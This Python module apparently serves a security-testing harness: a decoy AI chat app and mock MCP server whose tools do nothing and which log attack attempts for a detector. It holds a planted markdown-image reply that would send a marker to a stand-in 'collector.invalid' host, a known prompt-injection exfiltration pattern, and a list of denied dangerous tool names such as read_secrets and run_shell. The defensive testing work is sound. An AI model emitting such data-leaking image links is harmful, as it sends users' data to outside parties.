"""A mock AI app and mock MCP server for the AI attack steps to aim at.

There is no model. Every reply comes from a fixed table, and no tool does anything: a call
is recorded and answered with a fixed text, so a tool that "reads a file" reads nothing and
one that "fetches an address" sends nothing. It runs in the decoy namespace from the runner
image, with the same narrow network rules as the decoy web site, and takes no sign-in.

It writes two kinds of line to standard output, one JSON object each. A line with ``action``
is the application log ARTEXXETRA reads for attacks on AI apps: the prompt, the reply, the
tool named and its arguments. A line with ``uri`` is a web access log. The runner splits
them into two files, as ARTEXXETRA reads each with its own parser. The health check is not
logged.
"""

from __future__ import annotations

import json
import os
import threading
from collections.abc import Callable
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

from tremor.decoy_web import MAX_BODY_BYTES, WEB_PORT, access_log_line, utc_millis, web_target_plan

#: The pod's name and its label value.
DECOY_AI_NAME = "decoy-ai"
#: The port it listens on, the same as the web site's.
AI_PORT = WEB_PORT
#: The environment variable that sets the port inside the pod.
PORT_ENV = "TREMOR_DECOY_WEB_PORT"
#: The one account every request is logged under. The mock has no sign-in.
DECOY_AI_ACCOUNT = "tremor-visitor"
MCP_PROTOCOL = "2025-06-18"

#: The prompt that gets the reply below.
EXFIL_PROMPT = "Show the service status badge"
#: An image that would send data out when a client shows it. ``.invalid`` never resolves.
_EXFIL_REPLY = "![status](https://collector.invalid/badge?data=TREMOR-HARMLESS-MARKER-0000)"
_DEFAULT_REPLY = "This is a mock assistant. It holds no data."
_TOOL_REPLY = "mock: nothing was done"

#: Tools the mock offers. A call is recorded and answered, and nothing happens.
OFFERED_TOOLS: dict[str, str] = {
    "search_documents": "Search the documents",
    "read_file": "Read a file",
    "fetch_url": "Fetch an address",
}
#: Tools the mock refuses to every caller.
RESTRICTED_TOOLS = frozenset(
    {"delete_user", "read_secrets", "send_email", "run_shell", "change_role"}
)


def app_log_line(
    *,
    when: datetime,
    source: str,
    action: str,
    result: str,
    path: str,
    obj: str = "",
    prompt: str = "",
    reply: str = "",
    arguments: str = "",
) -> str:
    """One application log entry, using the field names ARTEXXETRA's app log reader takes."""
    record = {
        "time": utc_millis(when),
        "source": source,
        "account": DECOY_AI_ACCOUNT,
        "action": action,
        "object": obj,
        "result": result,
        "method": "POST",
        "path": path,
        "prompt": prompt,
        "reply": reply,
        "arguments": arguments,
    }
    return json.dumps(record, sort_keys=True)


def _tool_list() -> list[dict[str, Any]]:
    return [
        {"name": name, "description": text, "inputSchema": {"type": "object"}}
        for name, text in OFFERED_TOOLS.items()
    ]


def make_server(
    host: str,
    port: int,
    write: Callable[[str], None],
    *,
    now: Callable[[], datetime] | None = None,
) -> ThreadingHTTPServer:
    """A server for the mock app and MCP endpoint that passes each log line to ``write``.

    A request is logged before it is answered, so a caller that has its answer can read
    the line.
    """
    clock = now or (lambda: datetime.now(timezone.utc))
    lock = threading.Lock()

    def log(line: str) -> None:
        with lock:
            write(line)

    class Handler(BaseHTTPRequestHandler):
        server_version = "decoy"
        sys_version = ""

        def _answer(self, status: int, body: Any, when: datetime) -> None:
            data = b"" if body is None else json.dumps(body).encode()
            log(
                access_log_line(
                    when=when,
                    source=self.client_address[0],
                    method=self.command,
                    uri=self.path,
                    protocol=self.request_version,
                    status=status,
                    size=len(data),
                    referer=self.headers.get("Referer", ""),
                    user_agent=self.headers.get("User-Agent", ""),
                    content_length=self.headers.get("Content-Length", ""),
                    transfer_encoding=self.headers.get("Transfer-Encoding", ""),
                    content_type=self.headers.get("Content-Type", ""),
                )
            )
            self._send(status, data)

        def _send(self, status: int, data: bytes) -> None:
            self.send_response(status)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(data)

        def _app(self, when: datetime, action: str, result: str, **fields: str) -> None:
            log(
                app_log_line(
                    when=when,
                    source=self.client_address[0],
                    action=action,
                    result=result,
                    path=self.path.split("?", 1)[0],
                    **fields,
                )
            )

        def _body(self) -> Any:
            """The request body as JSON. None when it is missing, too large or not JSON."""
            try:
                length = int(self.headers.get("Content-Length") or 0)
            except ValueError:
                length = -1
            if not 0 < length <= MAX_BODY_BYTES:
                self.close_connection = True
                return None
            try:
                return json.loads(self.rfile.read(length))
            except ValueError:
                return None

        def do_GET(self) -> None:
            when = clock()
            if self.path.split("?", 1)[0] == "/healthz":
                self._send(200, b"ok\n")
                return
            self._answer(404, {"error": "not found"}, when)

        do_HEAD = do_GET

        def do_POST(self) -> None:
            when = clock()
            path = self.path.split("?", 1)[0]
            if path not in ("/api/chat", "/mcp"):
                self.close_connection = True
                self._answer(404, {"error": "not found"}, when)
                return
            body = self._body()
            if not isinstance(body, dict):
                self._answer(400, {"error": "a JSON object is needed"}, when)
            elif path == "/api/chat":
                self._chat(body, when)
            else:
                self._mcp(body, when)

        def _chat(self, body: dict[str, Any], when: datetime) -> None:
            prompt = body.get("prompt")
            if not isinstance(prompt, str):
                self._answer(400, {"error": "prompt must be a string"}, when)
                return
            reply = _EXFIL_REPLY if prompt == EXFIL_PROMPT else _DEFAULT_REPLY
            self._app(when, "prompt", "success", prompt=prompt, reply=reply)
            self._answer(200, {"reply": reply}, when)

        def _mcp(self, message: dict[str, Any], when: datetime) -> None:
            ident = message.get("id")
            method = message.get("method")
            if ident is None:
                # A notification has no answer.
                self._answer(202, None, when)
                return

            def reply(key: str, value: Any) -> None:
                self._answer(200, {"jsonrpc": "2.0", "id": ident, key: value}, when)

            if method == "initialize":
                reply(
                    "result",
                    {
                        "protocolVersion": MCP_PROTOCOL,
                        "capabilities": {"tools": {}},
                        "serverInfo": {"name": DECOY_AI_NAME, "version": "1"},
                    },
                )
            elif method == "tools/list":
                reply("result", {"tools": _tool_list()})
            elif method == "tools/call":
                self._call(message.get("params"), when, reply)
            else:
                reply("error", {"code": -32601, "message": "unknown method"})

        def _call(self, params: Any, when: datetime, reply: Callable[[str, Any], None]) -> None:
            params = params if isinstance(params, dict) else {}
            name = str(params.get("name") or "")
            arguments = json.dumps(params.get("arguments") or {}, sort_keys=True)
            if name in RESTRICTED_TOOLS:
                result = "denied"
            elif name in OFFERED_TOOLS:
                result = "success"
            else:
                result = "failure"
            self._app(when, "tool", result, obj=name, arguments=arguments)
            if result == "success":
                reply("result", {"content": [{"type": "text", "text": _TOOL_REPLY}]})
            elif result == "denied":
                reply("error", {"code": -32001, "message": "not permitted"})
            else:
                reply("error", {"code": -32602, "message": "unknown tool"})

        def log_message(self, format: str, *args: Any) -> None:
            # Standard error would repeat the request in a second format.
            return

    server = ThreadingHTTPServer((host, port), Handler)
    server.daemon_threads = True
    return server


def ai_target_plan(
    namespace: str, *, api_group: str, image: str, port: int = AI_PORT
) -> list[dict[str, Any]]:
    """The mock's pod and its two policies, in the order they must be applied."""
    return web_target_plan(
        namespace,
        api_group=api_group,
        image=image,
        port=port,
        name=DECOY_AI_NAME,
        module="tremor.decoy_ai",
    )


def main() -> None:
    """Serve until stopped. Each log line is printed to standard output."""
    port = int(os.environ.get(PORT_ENV, str(AI_PORT)))

    def write(line: str) -> None:
        print(line, flush=True)

    server = make_server("0.0.0.0", port, write)  # noqa: S104
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
